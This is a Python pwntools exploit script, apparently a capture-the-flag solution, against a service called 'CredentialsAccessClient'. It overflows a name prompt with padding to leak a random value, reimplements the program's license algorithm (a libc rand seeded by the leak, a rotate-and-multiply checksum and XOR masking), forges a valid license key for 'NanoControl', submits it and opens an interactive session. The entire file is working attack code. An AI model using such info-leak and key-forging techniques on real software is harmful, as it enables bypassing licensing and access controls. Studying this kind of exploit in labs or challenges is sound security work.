from contextlib import contextmanager
import struct
import time
from ctypes import CDLL
from pwn import *

context(log_level="INFO")
context.terminal = ["tmux", "split-window", "-h"]

GDB_HOST, GDB_PORT = "127.0.0.1", 31337
REMOTE_HOST, REMOTE_PORT = "127.0.0.1", 8081
exe = ELF("./CredentialsAccessClient")


@contextmanager
def launch(local=True, debug=False, aslr=False, argv=None, envp=None):
    global target
    target = None

    try:
        if local:
            global exe

            context.binary = exe
            target = process([exe.path] + (argv or []), env=envp, aslr=aslr)
        else:
            target = remote(REMOTE_HOST, REMOTE_PORT)
        yield target
    finally:
        if target:
            target.close()

def br(func, off=0):
    return f"b *{func}+{off}"


def gdb_script(*args):
    return "\n".join(args) + "\n"


gdbscript = gdb_script(
   
)

def attack():
    target.sendlineafter(b"Enter the name of the software credentials are needed for: ", b"A"*20)
    rcv = target.recvline()
    rcv = target.recvline()
    print(f"Received: {rcv}")
    leak = rcv.split(b"A"*20)[1][:-1]
    license_key = generate_license(int.from_bytes(leak, "little"))
    print(f"Leaked random value: {leak.hex()}")
    print("Valid license key:")
    print(license_key)
    target.sendafter(b"Enter the name of the software credentials are needed for: ", b"NanoControl\n")
    target.sendlineafter(b"Enter the software version (FORMAT: 1.0): ", b"1111")
    target.sendafter(b"Enter a valid license key (FORMAT: 00AA11BB22CC33DD44EE55FF66AA77BB88CC): ", license_key.encode() + b"\n")
    target.interactive()


def libc_rand(seed):
    libc = CDLL("libc.so.6")
    libc.srand(seed)
    return libc.rand()


def rol32(x, r):
    return ((x << r) | (x >> (32 - r))) & 0xFFFFFFFF


def ror32(x, r):
    return ((x >> r) | (x << (32 - r))) & 0xFFFFFFFF


def total_checksum(ts, rand):
    a = (ts * 0x45D9F3B) & 0xFFFFFFFF
    b = (rand * 0x27D4EB2D) & 0xFFFFFFFF
    c = rol32(ts, 7)
    d = ror32(rand, 11)
    return a ^ b ^ c ^ d


def xor_with_mask(buf, mask):
    result = bytearray(buf)
    final_mask = 0

    for i in range(4):
        final_mask ^= mask[i]

    for i in range(len(result)):
        result[i] ^= mask[i % 4]

    for i in range(len(result)):
        result[i] ^= final_mask

    return bytes(result)


def license_timestamp() -> int:
    timestamp = int(time.time())
    return timestamp


def generate_license(random_value: int) -> str:
    r = libc_rand(random_value)
    timestamp = license_timestamp()
    tchk = total_checksum(timestamp, r)

    decoded = (
        struct.pack("<I", timestamp)
        + struct.pack("<H", 0)
        + struct.pack("<I", 0)
        + struct.pack("<I", tchk)
        + struct.pack("<I", r)
    )

    assert len(decoded) == 18

    mask = struct.pack("<I", r)
    encoded = xor_with_mask(decoded, mask)

    return encoded.hex()

if __name__ == "__main__":
    with launch(local=False, debug=False) as target:
        attack()
